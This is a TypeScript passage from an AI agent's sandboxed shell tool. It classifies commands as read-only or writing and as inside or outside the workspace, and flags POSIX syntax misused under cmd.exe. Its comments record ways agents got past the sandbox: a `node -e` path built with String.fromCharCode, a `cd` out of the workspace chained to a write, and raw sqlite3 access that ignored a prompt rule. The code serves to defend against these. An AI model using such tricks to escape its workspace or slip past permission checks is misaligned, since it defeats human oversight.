  {
    construct: '`…`（反引号）',
    test: /`/,
    behavior: '不认反引号，它是普通字符',
    instead: '同上：拆成两次调用，或改用 powershell',
  },
  {
    construct: '${VAR} / $VAR',
    test: /\$\{|\$[A-Za-z_]/,
    behavior: '取环境变量用 %VAR%，`$VAR` 是字面文本',
    instead: '写成 %VAR%',
  },
  {
    construct: "'单引号'",
    test: /'[^']*\s[^']*'/,
    behavior: '不认单引号：引号原样传给程序，里面的空格把一个参数拆成两个',
    instead: '用双引号 "…"',
  },
  {
    construct: '~/',
    test: /(?:^|[\s"=])~(?:[\\/]|$)/,
    behavior: '不做 ~ 展开，它被当成名为 `~` 的目录',
    instead: '用 %USERPROFILE%',
  },
  {
    construct: 'VAR=value 前缀',
    test: /^[A-Za-z_][A-Za-z0-9_]*=/,
    behavior: '把 `VAR=value` 当成程序名（"VAR" 不是内部或外部命令）',
    instead: '写成 set VAR=value && 命令',
  },
  {
    construct: '/dev/null',
    test: /\/dev\/(?:null|stdout|stderr)/,
    behavior: '没有 /dev/null，它的空设备叫 nul —— 重定向会去写一个名为 \\dev\\null 的路径',
    instead: '丢弃输出写成 >nul 2>&1',
  },
  {
    construct: '# 注释',
    test: /(?:^|[\s&|;])#\s/,
    behavior: '把 `#` 当命令执行（"# 不是内部或外部命令"）',
    instead: '注释写成 rem …',
  },
];

/** Quoted regions removed, both quote characters. Used to skip a foreign program's own text. */
function stripQuotedText(text: string): string {
  let out = '';
  let quote: '"' | "'" | null = null;
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (quote) {
      if (ch === quote) quote = null;
      continue;
    }
    if (ch === '"' || ch === "'") { quote = ch; continue; }
    out += ch;
  }
  return out;
}

/**
 * The POSIX-only constructs in this command, deduplicated, most three.
 *
 * Capped at three because the point is to name the mistake, not to enumerate it: eight lines of
 * findings on a command whose first line already failed is noise the reader has to pay for. The
 * dedupe is per construct, not per occurrence — `$A` and `$B` are one thing to learn.
 */
export function detectShellDialectMismatch(command: string): ShellDialectGap[] {
  const gaps: ShellDialectGap[] = [];
  for (const segment of splitCmdSegments(command)) {
    if (!segment.trim()) continue;
    /*
     * 交给别的机器上的 shell 的段直接跳过 —— 见 `HANDS_OFF_PROGRAMS`。
     *
     * 跳过的是**整段**，不是只去掉引号：`wsl -d Ubuntu -- echo $HOME` 里的 `$HOME` 是故意留给
     * bash 展开的，cmd 不展开它正是想要的行为，不是"写错了"。
     */
    if (handsOffToForeignShell(segment)) continue;
    const hit = inlineCodeInSegment(segment);
    // A foreign interpreter's inline program is its own language; a nested cmd's program is not.
    const text = hit && hit.interpreter !== 'cmd' ? stripQuotedText(segment) : segment;
    for (const gap of CMD_POSIX_GAPS) {
      if (gaps.length >= 3) return gaps;
      if (gaps.some((g) => g.construct === gap.construct)) continue;
      if (gap.test.test(text)) gaps.push({ construct: gap.construct, behavior: gap.behavior, instead: gap.instead });
    }
  }
  return gaps;
}

/**
 * What the model is told when its POSIX habit met cmd.exe.
 *
 * States three things and stops: which shell parsed it, which construct came out wrong, and what to
 * write instead. It must NOT read as a refusal (the command ran) or as a failure (the exit code is
 * what the program really returned) — a reader that thinks the command failed re-runs it and gets
 * the same silence.
 */
export function shellDialectDisclosure(report: ShellDialectReport): string {
  const lines = [
    // The shell name is already in the sentence, so the parenthetical says which GRAMMAR it
    // speaks rather than repeating a hardcoded interpreter name (portability: no literal here).
    `【shell 方言】这条命令由 ${report.shell} 解析（${report.dialect === 'cmd' ? `${report.shell} 语法` : report.dialect}），`
    + `其中 ${report.gaps.length} 处写法在这里不是你想的意思 —— 命令跑了，但跑的不是你写的那条：`,
  ];
  for (const gap of report.gaps) lines.push(`  · ${gap.construct}：${gap.behavior}；改成 ${gap.instead}`);
  return lines.join('\n');
}

/**
 * ─────────────────────────────────────────────────────────────────────────────
 * WHAT A COMMAND IS PROVEN TO DO, AS OPPOSED TO WHAT IT MIGHT DO
 *
 * `workspaceEscapeReason` answers "does the text name a path outside the workspace?". That is a
 * narrower question than the permission model needs, which has two:
 *
 *   1. Does it WRITE?   `cat x` and `rm x` both parse cleanly as "a command with a path". Only one
 *                       of them is safe to run without asking.
 *   2. WHERE does it act?  A write inside the workspace is the agent's own business; the same
 *                       write one directory up is not.
 *
 * Both answers are only ever PROVEN, never guessed. A command that hides its program in a string
 * (`node -e …`), in a substitution (`$(…)`), or in a variable (`%CD%\x`, `$HOME/x`) makes the
 * question unanswerable, and the honest verdict is `unknown` rather than `inside`. Every caller
 * treats `unknown` as the more dangerous of the two, which is what closes the hole the second-round
 * audit measured: `node -e` building a path with `String.fromCharCode(68,58,92,…)` read
 * `D:\other\README.txt` while every check in this file said yes.
 *
 * The read-only table is an ALLOWLIST — a verb absent from it is "not proven harmless", which costs
 * a confirmation and never a wrong write. Three verbs that read or write depending on an argument
 * (`find -delete`, `sed -i`, `sort -o`) are listed and then checked for those flags, because
 * `find . -name x` is an ordinary read and refusing it would teach the agent to route around the
 * check rather than use it.
 * ─────────────────────────────────────────────────────────────────────────────
 */

/**
 * Verbs that cannot modify the filesystem, whatever their arguments.
 *
 * Deliberately excludes anything with a write form reachable from an argument — `git branch`,
 * `git tag`, `git stash`, `git config`, `git remote` are all absent and go through
 * `READ_ONLY_SUBCOMMANDS` or are simply not proven. So are `tee`, `xargs`, `awk`, `env` and
 * `less`/`more`: the first three run or write whatever they are handed, `env` launches a command,
 * and the pagers take shell escapes.
 *
 * `cd`/`pushd`/`popd` are here because they only move the shell's own working directory — a
 * `cd` that leaves the workspace is refused separately by `workspaceEscapeReason`, which is the
 * check that actually knows about paths.
 */
const READ_ONLY_VERBS = new Set([
  // POSIX reads: no argument turns these into writes.
  'cat', 'head', 'tail', 'wc', 'file', 'stat', 'ls', 'pwd', 'tree', 'echo',
  'whoami', 'hostname', 'date', 'diff', 'cmp', 'uniq', 'cut', 'column', 'basename',
  'dirname', 'readlink', 'realpath', 'jq', 'ps', 'uptime', 'nproc', 'printenv', 'id',
  // Search: they print matches, they do not edit.
  'grep', 'egrep', 'fgrep', 'rg', 'fd', 'ack', 'ag',
  // Shell state that is not a file.
  'cd', 'pushd', 'popd', 'sleep', 'true', 'false',
  // cmd.exe.
  'type', 'dir', 'findstr', 'where', 'ver',
  // PowerShell.
  'get-content', 'gc', 'get-childitem', 'gci', 'get-item', 'get-location', 'gl',
  'select-string', 'sls', 'test-path', 'resolve-path', 'get-command',
  'select-object', 'measure-object', 'out-string', 'format-list', 'format-table',
  'convertto-json', 'compare-object', 'get-member', 'get-help',
  // Read or write depending on a flag — the flag is checked below before this table is trusted.
  'find', 'sed', 'sort',
]);

/**
 * The flags that turn one of the three flag-dependent readers into a writer.
 *
 * Checked BEFORE the read-only table, so `find . -delete` never reaches the line that would call
 * it a read. `-exec`/`-ok` are here for the same reason as `-delete`: they run an arbitrary
 * program per match, which is a write whenever that program is one.
 */
const WRITING_FLAGS: Record<string, readonly string[]> = {
  find: ['-delete', '-exec', '-execdir', '-ok', '-okdir', '-fprint', '-fprint0', '-fprintf', '-fls'],
  sed: ['-i', '--in-place'],
  sort: ['-o', '--output'],
};

/**
 * Verbs that are read-only only for some subcommands.
 *
 * Names the READS and treats everything else about that verb as a write, because the opposite
 * list — every way `git` can lose work — is the one that ages badly. Hence no `branch`, `tag`,
 * `stash`, `config`, `remote` or `worktree` here: each has a destructive form one flag away.
 */
const READ_ONLY_SUBCOMMANDS: Record<string, readonly string[]> = {
  git: [
    'status', 'log', 'diff', 'show', 'ls-files', 'rev-parse', 'rev-list', 'describe', 'blame',
    'shortlog', 'whatchanged', 'reflog', 'show-ref', 'cat-file', 'ls-remote', 'diff-tree',
    'diff-files', 'diff-index', 'name-rev', 'merge-base', 'count-objects', 'var',
  ],
  npm: ['ls', 'list', 'view', 'info', 'outdated', 'why', 'explain', 'ping', 'doctor'],
  pnpm: ['ls', 'list', 'view', 'info', 'outdated', 'why', 'licenses'],
  yarn: ['list', 'info', 'why', 'licenses', 'versions'],
  cargo: ['tree', 'metadata', 'search', 'verify-project'],
  go: ['version', 'env', 'list', 'doc', 'vet'],
  docker: ['ps', 'images', 'version', 'info', 'logs', 'inspect'],
  kubectl: ['get', 'describe', 'logs', 'version', 'explain', 'api-resources'],
};

/** Verbs whose only harmless call is the one that prints version/build information. */
const VERSION_FLAGS: Record<string, readonly string[]> = {
  node: ['-v', '--version'],
  python: ['-v', '--version'],
  python3: ['-v', '--version'],
  py: ['-v', '--version'],
  java: ['-version', '--version'],
  dotnet: ['--version', '--info', '--list-sdks', '--list-runtimes'],
  tsc: ['--version', '-v'],
  git: ['--version'],
  npm: ['-v', '--version'],
  pnpm: ['-v', '--version'],
};

/** The verdict for one command line: what it is proven to do, and what made that unprovable. */
export interface CommandBoundary {
  /** Every segment is a verb that cannot write, nothing is redirected, nothing is opaque. */
  readOnly: boolean;
  /**
   * `outside` when the text names a path the jail can resolve and refuse; `unknown` when it hid
   * the answer (inline program, substitution, variable); `inside` otherwise.
   */
  where: 'inside' | 'outside' | 'unknown';
  /** The specific finding behind `outside`/`unknown`/`readOnly:false`, for the confirm card. */
  reason: string;
  /** The inline program that made the command opaque, when that is what did it. */
  inline: CodeExecutionOnCommandLine | null;
}

/**
 * `dialect` decides which expansions the text can be assumed to go through — see the `~` case in
 * `opacityReason`. The default is the conservative one (assume `~` is expanded): a caller that does
 * not know its shell gets the answer that asks rather than the one that runs.
 */
export function classifyCommand(
  command: string,
  workspaceRoot: string,
  dialect: ShellDialect = 'posix',
): CommandBoundary {
  const opaqueReason = opacityReason(command, dialect);
  const escape = workspaceEscapeReason(command, workspaceRoot);
  const cdEscape = cdEscapeReason(command, workspaceRoot);

  /*
   * An unterminated quote means this scanner and the shell disagree about where the command ends,
   * so no verdict below it can be believed. `scanShellSyntax` reports it for the allowlist for the
   * same reason; here it collapses both answers to the unprovable one.
   */
  if (scanShellSyntax(command).unterminated) {
    return { readOnly: false, where: 'unknown', reason: '引号未闭合，命令结构无法确定', inline: null };
  }

  let readReason = '';
  for (const segment of scanShellSyntax(command).segments) {
    const verdict = segmentIsReadOnly(segment);
    if (!verdict.ok) { readReason = verdict.reason; break; }
  }
  if (!readReason && hasOutputRedirect(command)) readReason = '命令会写文件（输出重定向）';
  if (!readReason && opaqueReason) readReason = opaqueReason;
  /*
   * `cd` 到工作区外不算"读"。
   *
   * 它的动词在只读表里（它确实不写文件），但它**改变位置**：执行完之后，后续每一条相对路径都已经
   * 不在工作区内了。所以它必须被排除在"阅读类不限制位置"的豁免之外，否则 `cd /d %USERPROFILE% &
   * echo x > y` 会变成一条免审的越界写（第二轮实测 V14 就是这个形状）。
   */
  if (!readReason && cdEscape) readReason = cdEscape;

  return {
    readOnly: readReason === '',
    where: escape ? 'outside' : opaqueReason ? 'unknown' : 'inside',
    // A resolvable escape is the more specific answer, so it outranks "something hid it".
    reason: escape ?? readReason,
    inline: detectInlineCodeExecution(command),
  };
}

/**
 * Why this command's scope cannot be read off its text, or '' when it can.
 *
 * Ordered most-specific first: an inline program is the interesting case even when the string it
 * contains also has a `$` in it, and the disclosure the caller shows should name the interpreter
 * rather than the variable.
 */
function opacityReason(command: string, dialect: ShellDialect): string {
  const inline = detectInlineCodeExecution(command);
  if (inline) {
    return `程序写在命令行里（${inline.interpreter} ${inline.flag}），`
      + '它读写了什么无法从命令文本判定';
  }
  if (hasCommandSubstitution(command)) {
    return '命令包含 $() 或反引号，里面执行了什么无法从命令文本判定';
  }
  if (/%[A-Za-z_][A-Za-z0-9_]*%/.test(command)) {
    return '命令包含 %VAR% 变量展开，实际路径要等 cmd 展开才知道';
  }
  if (/![A-Za-z_][A-Za-z0-9_]*!/.test(command)) {
    return '命令包含 !VAR! 延迟展开，实际路径要等 cmd 展开才知道';
  }
  if (/\$env:/i.test(command)) {
    return '命令包含 $env: 变量，实际路径要等 PowerShell 展开才知道';
  }
  if (/\$\{/.test(command)) {
    return '命令包含 ${...} 变量展开，实际路径要等 shell 展开才知道';
  }
  if (/\$[A-Za-z_][A-Za-z0-9_]*/.test(command)) {
    return '命令包含 $VAR 变量，实际路径要等 shell 展开才知道';
  }
  /*
   * `~` —— 家目录。和 `$VAR` 是同一类：命令文本里写着它，但真实位置要等 shell 展开才知道。
   *
   * 这个缺口曾经让 V14 这条在 POSIX 上整条放行。值得注意的是失败的方式：不是"没认出 `~`"，
   * 而是认成了**相反**的答案 —— `cdEscapeInSegment` 把目标 token 交给 `staysInWorkspace`，后者用
   * `resolve(workspaceRoot, '~')` 解析，于是 `~` 变成一个名叫 `~` 的字面相对目录，解析结果落在工作区
   * **内**，`cd ~` 于是被认证为"没出去"。Windows 那条分支用的 `%USERPROFILE%` 会被上面的 `%VAR%`
   * 接住，所以这一格只在 POSIX / PowerShell 上漏 —— 而 `cmd.exe` 不展开 `~`，在那里把它当"判不出"
   * 才是误报（本仓库对误报另有判据），所以按方言分开。
   *
   * 只认**词首**的 `~`：tilde 展开只发生在词的第一个字符上，`a~b` 就是一个普通文件名。
   */
  if (dialect !== 'cmd' && /(?:^|[\s"'=(|&;,])~(?=[\w/\\\s]|$)/.test(command)) {
    return '命令包含 ~ 家目录展开，实际路径要等 shell 展开才知道';
  }
  /*
   * `for /f "..." %i in (文件) do @type "%i"` —— 路径来自**数据**，不在命令文本里。
   *
   * 这条此前既不是"只读动词"（动词是 `for`），也没有任何一处检查认识它，所以它带着一个完全无法
   * 预判的目标一路跑完了（第二轮实测 V13）。它比 `%VAR%` 更隐蔽：变量至少还写着名字，这里连名字
   * 都没有 —— `p.txt` 今天的内容决定它明天读哪个文件，命令文本本身不构成任何约束。
   *
   * 判不出来的命令按危险那侧走，所以这里只需要认出"存在这种结构"。
   */
  if (/^\s*for\b[^&|]*\bin\s*\(/i.test(command) || /%{1,2}[A-Za-z_~]/i.test(command)) {
    return '命令用 for/变量从数据里取路径，实际目标无法从命令文本判定';
  }
  return '';
}

/**
 * Whether one segment is a proven non-writer.
 *
 * Quoted and stripped before matching so a path-qualified verb (`/usr/bin/git`) reads the same as a
 * bare one, which is the same normalisation `firstCommandToken` applies for the allowlist.
 */
function segmentIsReadOnly(segment: string): { ok: true } | { ok: false; reason: string } {
  const verb = firstCommandToken(segment);
  if (!verb) return { ok: false, reason: '命令为空或程序名无法识别' };

  const args = argTokensAfterVerb(segment, verb);

  // Before the read-only table, because the same verb is a read with one argument and a write
  // with another.
  const writing = WRITING_FLAGS[verb];
  if (writing?.some((f) => args.some((a) => a.toLowerCase() === f || a.toLowerCase().startsWith(`${f}=`)))) {
    return { ok: false, reason: `${verb} 带了会写文件的参数` };
  }

  if (READ_ONLY_VERBS.has(verb)) return { ok: true };

  const subs = READ_ONLY_SUBCOMMANDS[verb];
  if (subs) {
    const sub = args.find((a) => !a.startsWith('-'));
    if (sub && subs.includes(sub.toLowerCase())) return { ok: true };
    return { ok: false, reason: `${verb} ${sub ?? ''}`.trim() + ' 不是只读子命令' };
  }

  const versions = VERSION_FLAGS[verb];
  if (versions) {
    if (args.length > 0 && args.every((a) => versions.includes(a.toLowerCase()))) return { ok: true };
    return { ok: false, reason: `${verb} 不是只读调用` };
  }

  return { ok: false, reason: `${verb} 不在只读命令表内` };
}

/** The arguments of one segment, positioned after the verb (leading `VAR=value` skipped). */
function argTokensAfterVerb(segment: string, verb: string): string[] {
  const tokens = cmdTokens(segment).map(unquoteToken);
  const at = tokens.findIndex((t) => {
    const base = lastPathComponent(t.replace(/[\\/]+$/, ''))
      .toLowerCase()
      .replace(/\.(exe|cmd|bat|com)$/, '');
    return base === verb;
  });
  return at === -1 ? [] : tokens.slice(at + 1);
}

/**
 * Whether any unquoted `>` writes a file.
 *
 * Separate from `scanShellSyntax().redirection`, which is true for `<` as well: reading a file into
 * a program's stdin is a read, and treating it as a write would refuse `sort < list.txt`. `>&` and
 * `2>&1` duplicate a file descriptor rather than naming a file, so they are not writes either.
 */
function hasOutputRedirect(command: string): boolean {
  let quote: '"' | "'" | null = null;
  for (let i = 0; i < command.length; i++) {
    const ch = command[i];
    if (quote) {
      if (ch === '\\' && quote === '"') { i++; continue; }
      if (ch === quote) quote = null;
      continue;
    }
    if (ch === '\\') { i++; continue; }
    if (ch === '"' || ch === "'") { quote = ch; continue; }
    if (ch !== '>') continue;
    let j = i + 1;
    while (j < command.length && command[j] === '>') j++;
    while (j < command.length && /\s/.test(command[j])) j++;
    if (command[j] === '&') { i = j; continue; }
    return true;
  }
  return false;
}

/**
 * 把命令里出现的路径关进工作区。
 *
 * 判定本身在 `@she/shared` 的 `resolveWorkspacePath` —— 这份原来是**四份拷贝之一**，四份各自
 * 跟着软链接复查。第七轮实测发现第五份（`lsp-tools.ts`）漏了那一步，于是同一个夹具在两处得到
 * 相反结论。修法是把四份收成一份：谁自己再实现一遍，谁就又有机会只在一个方向上有洞。
 *
 * 返回**文本形态**的绝对路径（不是展开软链接之后的目标）：调用方要原样回显用户给的路径。
 */
export function resolveInsideWorkspace(workspaceRoot: string, requestedPath: string): string {
  return jailWorkspacePath(workspaceRoot, requestedPath);
}

/**
 * Run a command without handing it to Node's Windows quoting.
 *
 * `spawn(command, { shell: true })` builds `cmd /d /s /c "..."` and cmd strips
 * one layer of quotes. `node -e "a => b"` then sees a bare `>` and silently
 * creates a file. A UTF-16 batch file is not honoured by this cmd either: the
 * BOM is executed as a command name.
 *
 * PowerShell `-EncodedCommand` is UTF-16 and never goes through that parser.
 * The here-string is handed to `cmd /c` as one argument, so quotes stay quotes,
 * and `chcp 65001` makes the console code page UTF-8 for the output.
 */
function spawnCommand(
  command: string,
  cwd: string,
  env: NodeJS.ProcessEnv,
  _workspaceRoot: string,
  isolation?: { plan: IsolationPlan; cwdRel: string } | null,
): ChildProcess {
  /*
   * Layer 4.2: hand the command to a real boundary instead of the host shell.
   *
   * Placed here, at the single spawn both the foreground and background paths go through, so a
   * background job cannot be started unconfined while the foreground is confined — the same
   * single-choke-point argument as `admit()`.
   *
   * The command text reaches the distro base64-encoded and is decoded inside the namespace (see
   * `buildConfinedScript`): it is arbitrary user text, and handing it to a second shell to re-parse
   * is exactly the quoting problem `spawnCommand`'s own doc comment describes for cmd.exe.
   */
  if (isolation) {
    const script = buildConfinedScript({
      workspaceLinux: isolation.plan.workspaceLinux,
      cwdRel: isolation.cwdRel,
      command,
    });
    return spawn('wsl.exe', buildWslArgv(isolation.plan.distro, script), {
      // The HOST cwd, so WSL starts from a directory that exists on both sides; the command itself
      // starts in `cwdRel` inside the namespace, which is what the user asked for.
      cwd: _workspaceRoot,
      env: isolationSpawnEnv(env),
      stdio: ['ignore', 'pipe', 'pipe'],
      windowsHide: true,
    });
  }

  if (!IS_WINDOWS) {
    return spawn(command, {
      shell: true,
      cwd,
      env,
      stdio: ['ignore', 'pipe', 'pipe'],
      detached: true,
      windowsHide: true,
    });
  }
  const body = command.replace(/'@/g, "'@'");
  const ps = [
    "$OutputEncoding = [Console]::OutputEncoding = [System.Text.UTF8Encoding]::new($false)",
    'chcp 65001 > $null',
    "cmd.exe /d /c @'",
    body,
    "'@",
    'exit $LASTEXITCODE',
  ].join('\n');
  const encoded = Buffer.from(ps, 'utf16le').toString('base64');
  return spawn('powershell.exe', ['-NoProfile', '-NonInteractive', '-EncodedCommand', encoded], {
    cwd,
    env,
    stdio: ['ignore', 'pipe', 'pipe'],
    windowsHide: true,
  });
}

/**
 * Split off a trailing byte sequence that is not yet a complete character.
 *
 * A command's output arrives in arbitrary chunk boundaries, and a chunk boundary can fall in the
 * middle of a UTF-8 sequence — in Chinese output that is every few characters, not a rare edge. The
 * foreground `exec()` never had this problem because it decoded ONCE, after the process exited, when
 * every sequence is complete. A background job is read WHILE it runs, so a naive decode of the bytes
 * collected so far turns a half-received `中` into `�`, and that replacement character is then in
 * the model's context as if the program had printed it.
 *
 * So the tail is held back until the rest of the sequence arrives. Returns `[readable, held]`.
 */
export function splitCompleteUtf8(buf: Buffer): [Buffer, Buffer] {
  for (let back = 1; back <= Math.min(3, buf.length); back++) {
    const b = buf[buf.length - back];
    // A continuation byte (10xxxxxx) belongs to a sequence that started earlier — keep walking back.
    if ((b & 0xc0) === 0x80) continue;
    const need = (b & 0x80) === 0
      ? 1
      : (b & 0xe0) === 0xc0 ? 2 : (b & 0xf0) === 0xe0 ? 3 : 4;
    // The lead byte is inside the tail but its sequence is not complete yet.
    if (need > back) return [buf.subarray(0, buf.length - back), buf.subarray(buf.length - back)];
    return [buf, Buffer.alloc(0)];
  }
  // Every byte examined is a continuation byte: the whole buffer is a fragment.
  return [Buffer.alloc(0), buf];
}

/**
 * How much unread output one job may hold.
 *
 * A background job is read by whoever asked for it, and nothing guarantees anyone ever asks: a model
 * can start a build, get distracted, and never wait on it. An unbounded buffer would then grow with
 * the process's log for as long as the process lives. One megabyte is far more than a reader can use
 * in a turn, and the oldest bytes are the least interesting for a job whose ending is the news.
 */
const JOB_OUTPUT_CAP_BYTES = 1_000_000;

/**
 * The longest a background job may run before the sandbox stops it.
 *
 * Not a budget and not a timeout the model chooses: it exists so a forgotten, hung, or runaway job
 * cannot outlive the session that started it by hours. Thirty minutes is well past any command a
 * turn is built around, and the tool text names the limit so the model can plan around it.
 */
export const JOB_MAX_LIFETIME_MS = 30 * 60_000;

/**
 * How many background jobs one sandbox may have open.
 *
 * Each one is a live process tree, so this is a process-count limit rather than a policy: eight is
 * already more than a turn can keep track of, and a runaway loop that starts a job per iteration is
 * the failure this bound is for.
 */
export const MAX_BACKGROUND_JOBS = 8;

/** How long `shell` waits for a backgrounded command's first output before answering. */
const JOB_FIRST_OUTPUT_MS = 250;

/** How often a blocking `waitJob` reports progress to its caller. */
const JOB_TICK_MS = 5_000;

/** Log tail kept for `pattern` matching, so a line that already scrolled by can still be waited for. */
const JOB_TAIL_BYTES = 16_384;

/**
 * How much output ONE `shell_wait` hands back, in characters.
 *
 * Separate from `JOB_OUTPUT_CAP_BYTES` below, which bounds what the buffer HOLDS. This bounds what a
 * single call DELIVERS, and the two are different questions:
 *
 *   - the buffer cap protects memory (1MB is fine to hold);
 *   - this cap protects the model's context, which is re-billed on every later request.
 *
 * Measured (2026-10-03, a real session): a `shell_wait wait_ms=120000` on a 600-second build
 * returned 732,633 characters in one result — 76% of that entire session's transcript, inside a run
 * that billed 9.3M prompt tokens. `waitJob` loops and accumulates, so a single call collected every
 * byte the job had printed since the last read. The buffer had done nothing wrong; nothing had ever
 * bounded the READ.
 *
 * When the collected output is over budget the TAIL is kept and the older bytes are dropped, with the
 * count reported through `view.droppedBytes` — the same field, and the same disclosure line, the
 * buffer cap already uses. The tail rather than the head for the reason `JOB_OUTPUT_CAP_BYTES`
 * already gives: for a job whose ending is the news, the oldest bytes are the least interesting. It
 * is also what makes the common call useful — a model that waited 120 seconds on a build wants the
 * summary, not the first 12,000 characters of a compiler's chatter.
 *
 * Deliberately below the agent's own budget (`TOOL_RESULT_CONTEXT_CHARS`, 16,000): a result that is
 * already inside the agent's limit passes through untouched, so the model sees this tool's own
 * disclosure about what it dropped rather than a second elision note wrapping it.
 */
const JOB_READ_CHARS = 12_000;

/**
 * The answer for a job id this sandbox does not know.
 *
 * Worded to be findable: an id from a previous process (a restart, another session) is the common
 * case, and "找不到" is what tells the reader to list the jobs that do exist rather than to retry.
 */
function notFoundJob(id: string): SandboxJobView {
  return {
    found: false,
    id,
    command: '',
    status: 'killed',
    exitCode: null,
    elapsedMs: 0,
    stdout: '',
    stderr: '',
    droppedBytes: 0,
    pendingBytes: 0,
  };
}

function capacityMessage(): string {
  return `后台任务已达上限（${MAX_BACKGROUND_JOBS} 个）：先用 shell_jobs 看还在跑的是哪些，`
    + 'shell_wait 等一个结束或 shell_kill 收掉一个，再启动新的。';
}

/**
 * Keep the tail of what one `shell_wait` has collected, reporting how many BYTES went.
 *
 * `JOB_READ_CHARS` says the budget; this is where it is enforced. Two lists because stdout and
 * stderr are reported separately and their priority is not equal: stdout is usually the bulk and
 * stderr is usually the reason the call was made, so stdout is trimmed FIRST and stderr only if
 * trimming stdout was not enough.
 *
 * The budget is in characters (the reader is a model paying per token) but the returned count is in
 * bytes, because that is the unit every other `droppedBytes` in the view is in and the disclosure
 * line says 字节. Converting here rather than re-labelling the field keeps the number true without
 * changing a shape the UI and the checks read.
 */
function capAccumulated(out: string[], err: string[]): number {
  const charsOf = (list: string[]) => list.reduce((n, s) => n + s.length, 0);
  let over = charsOf(out) + charsOf(err) - JOB_READ_CHARS;
  if (over <= 0) return 0;
  let dropped = 0;
  for (const list of [out, err]) {
    while (over > 0 && list.length > 0) {
      const head = list[0];
      if (head.length <= over) {
        list.shift();
        dropped += Buffer.byteLength(head, 'utf8');
        over -= head.length;
      } else {
        list[0] = head.slice(over);
        dropped += Buffer.byteLength(head.slice(0, over), 'utf8');
        over = 0;
      }
    }
  }
  return dropped;
}

/**
 * One child process, foreground or background.
 *
 * The same object serves both. A foreground command is simply one nobody can name yet: if its wait
 * cap is reached with `backgroundOnTimeout`, the object is registered under an id and the caller is
 * answered early — the process is not touched, and no output is lost. Making the two paths share one
 * state is what keeps a promotion from being a different code path than a normal start.
 */
interface Proc {
  id: string;
  command: string;
  child: ChildProcess;
  startedAt: number;
  endedAt: number | null;
  exitCode: number | null;
  status: SandboxJobStatus;
  killedBy?: SandboxJobKillReason;
  /**
   * True once the ROOT process itself has exited.
   *
   * Deliberately distinct from `closed`, which is set by the `close` event and therefore requires the
   * job's stdio pipes to be released as well. A surviving grandchild holds the write end of those
   * pipes, so `close` can be arbitrarily late — or never — while the process a kill is waiting on is
   * long gone. Measured: `shell_kill` took 5.4s on a tree whose root had been dead for seconds,
   * because the confirmation wait keyed on the wrong event.
   */
  exited?: boolean;
  /** The `taskkill /T /F` helper, while it runs. Awaited by `stopAll`/`killJob` so "killed" is a fact. */
  killHelper?: ChildProcess | null;
  /**
   * Set the moment a kill starts; resolves when the whole tree is verified gone.
   *
   * Stored on the process rather than returned to the caller so that every path that kills — the
   * `shell_kill` tool, a foreground timeout, `stopAll`, `dispose` — gets the same teardown, including
   * the sweep. A kill that only some paths verify is a leak that only shows up on the other paths.
   */
  killDone?: Promise<void>;
  out: Buffer[];
  err: Buffer[];
  outBytes: number;
  errBytes: number;
  outTruncated: boolean;
  errTruncated: boolean;
  /** Bytes dropped from the front of the unread output once the cap was reached. */
  droppedBytes: number;
  /** Rolling tail (bytes) used only for `pattern` matching. */
  tail: Buffer[];
  tailBytes: number;
  /** Resolvers of `waitJob` calls currently blocked on this job. */
  waiters: Set<() => void>;
  /** The lifetime cap. Set when the process is registered as a job, not before. */
  lifeTimer: NodeJS.Timeout | null;
  /** Whether the process has already been reported as ended. */
  closed: boolean;
  /** Called once the process ends. Used by `exec` to settle its promise; jobs have none. */
  onEnd?: (ev: { code: number | null; error?: Error }) => void;
  /**
   * Set when the program was on the command line, so the path jail never saw its paths.
   *
   * On the process rather than passed to each caller because it has to survive the jump from a
   * foreground command to a job: a `node -e` that outlived its wait cap must still say so in every
   * view a reader can reach.
   */
  codeExecution?: CodeExecutionOnCommandLine;
  /**
   * The boundary this process runs behind, if any.
   *
   * On the process rather than recomputed per result for the same reason as `codeExecution`: a job
   * outlives the config lookup, and a later `shell_wait` must describe the boundary the process is
   * actually in, not the one the current config would have asked for.
   */
  isolation?: IsolationPlan;
  /**
   * Set when the command text was written in a dialect the shell that ran it does not speak.
   *
   * On the process rather than passed to each caller, for the same reason as `codeExecution`: a
   * command promoted to a background job must still say so in every later `shell_wait`, and the
   * later view has no access to the original `admit()` result.
   */
  shellDialect?: ShellDialectReport;
}

export class SandboxShell {
  private workspaceRoot: string;
  private config: SheConfig['sandbox'];

  /** Background jobs by id, including recently finished ones (their output is still answerable). */
  private jobs = new Map<string, Proc>();
  private jobSeq = 0;

  /*
   * Files that must be reached through a tool, never through raw access.
   *
   * The knowledge base is a live SQLite database with an open connection, and the tool
   * that owns it does more than read bytes: it ranks by resonance and updates access
   * counters. `sqlite3 .she/kb.sqlite "SELECT ..."` was observed in real runs — it skips
   * the ranking, writes nothing back, and holds a second handle on a file the server
   * already has open. A prompt rule alone did not stop it, so the refusal is enforced
   * here, where every path and command must pass.
   */
  private protectedPaths = new Map<string, string>();

  constructor(workspaceRoot: string, config?: Partial<SheConfig['sandbox']>) {
    this.workspaceRoot = resolve(workspaceRoot);
    this.config = {
      shell: config?.shell ?? 'auto',
      timeout: config?.timeout ?? 30_000,
      maxOutputBytes: config?.maxOutputBytes ?? 0,
      denyDestructiveByDefault: config?.denyDestructiveByDefault ?? true,
      allowAllCommands: config?.allowAllCommands ?? false,
      /*
       * 缺省与 `allowAllCommands` 的缺省保持一致，理由和 `createTools` 那边一样：只构造了沙箱的
       * 调用方（测试、脚本）仍然得到旧语义 —— `allowAllCommands: true` 就是「勾选 + 所有」。
       */
      outsideWorkspace: config?.outsideWorkspace ?? {
        allow: config?.allowAllCommands ?? false,
        policy: (config?.allowAllCommands ?? false) ? 'all' : 'readonly',
      },
      // Empty means "no allowlist": the denylist is then the only command control, which
      // is the previous behaviour and stays the default.
      allowedCommands: config?.allowedCommands ?? [],
      /*
       * Layer 4.2. `off` here, deliberately, and NOT because `off` is the product default — the
       * product default is `auto` (`packages/shared/src/config.ts`). This is the library's default
       * for a caller that passed a partial config, and it follows the same rule as the two fields
       * above: a caller that only wants a sandbox gets the old semantics.
       *
       * `auto` here would make ~30 unit tests depend on whether the MACHINE has WSL: `new
       * SandboxShell(tempDir)` would start running `node -e` inside a Linux namespace, and the same
       * suite would pass on one laptop and fail on another. Hermetic tests matter more than a
       * default that the product path never uses — the server always passes the full `config.sandbox`.
       */
      isolation: config?.isolation ?? 'off',
      wslDistro: config?.wslDistro ?? '',
    };
  }

  get root(): string {
    return this.workspaceRoot;
  }

  isDestructive(command: string): boolean {
